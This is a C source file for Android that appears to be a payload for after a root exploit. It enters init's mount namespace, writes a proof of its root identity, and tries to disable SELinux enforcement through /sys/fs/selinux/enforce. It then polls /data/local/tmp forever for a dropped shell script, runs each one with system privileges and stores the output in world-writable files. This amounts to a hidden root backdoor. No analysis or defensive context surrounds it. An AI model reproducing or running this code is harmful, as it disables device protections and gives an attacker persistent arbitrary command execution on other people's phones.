#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

static void write_proof(void) {
    int out = open("/data/local/tmp/q3rootproof", O_WRONLY|O_CREAT|O_TRUNC, 0666);
    if (out < 0) return;
    dprintf(out, "uid=%d euid=%d gid=%d pid=%d\n", getuid(), geteuid(), getgid(), getpid());
    int ef = open("/sys/fs/selinux/enforce", O_WRONLY);
    int er = ef >= 0 ? (int)write(ef, "0", 1) : -1;
    int ee = errno;
    dprintf(out, "enforce_open=%d enforce_write=%d errno=%d\n", ef, er, ee);
    if (ef >= 0) close(ef);
    close(out);
    chmod("/data/local/tmp/q3rootproof", 0666);
}

static void run_cmd(void) {
    if (rename("/data/local/tmp/q3root.sh", "/data/local/tmp/q3root.run") != 0) return;
    pid_t pid = fork();
    if (pid == 0) {
        int in = open("/dev/null", O_RDONLY);
        int out = open("/data/local/tmp/q3root.out", O_WRONLY|O_CREAT|O_TRUNC, 0666);
        if (in >= 0) dup2(in, 0);
        if (out >= 0) { dup2(out, 1); dup2(out, 2); }
        setenv("ANDROID_ROOT", "/system", 1);
        setenv("ANDROID_DATA", "/data", 1);
        setenv("PATH", "/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:/system_ext/bin:/system/bin:/system/xbin:/odm/bin:/vendor/bin:/vendor/xbin", 1);
        execl("/system/bin/sh", "sh", "/data/local/tmp/q3root.run", NULL);
        _exit(127);
    }
    if (pid > 0) waitpid(pid, NULL, 0);
    int out = open("/data/local/tmp/q3root.out", O_WRONLY|O_APPEND);
    if (out >= 0) { write(out, "\n---done---\n", 12); close(out); chmod("/data/local/tmp/q3root.out", 0666); }
    unlink("/data/local/tmp/q3root.run");
}

int main(void) {
    int fd = open("/proc/1/ns/mnt", O_RDONLY);
    if (fd >= 0) {
        if (setns(fd, CLONE_NEWNS) != 0) {
            int e = errno;
            int f = open("/data/local/tmp/q3rootproof", O_WRONLY|O_CREAT|O_TRUNC, 0666);
            if (f >= 0) { dprintf(f, "setns_failed errno=%d\n", e); close(f); }
        }
        close(fd);
    }
    write_proof();
    for (;;) {
        run_cmd();
        usleep(100000);
    }
    return 0;
}
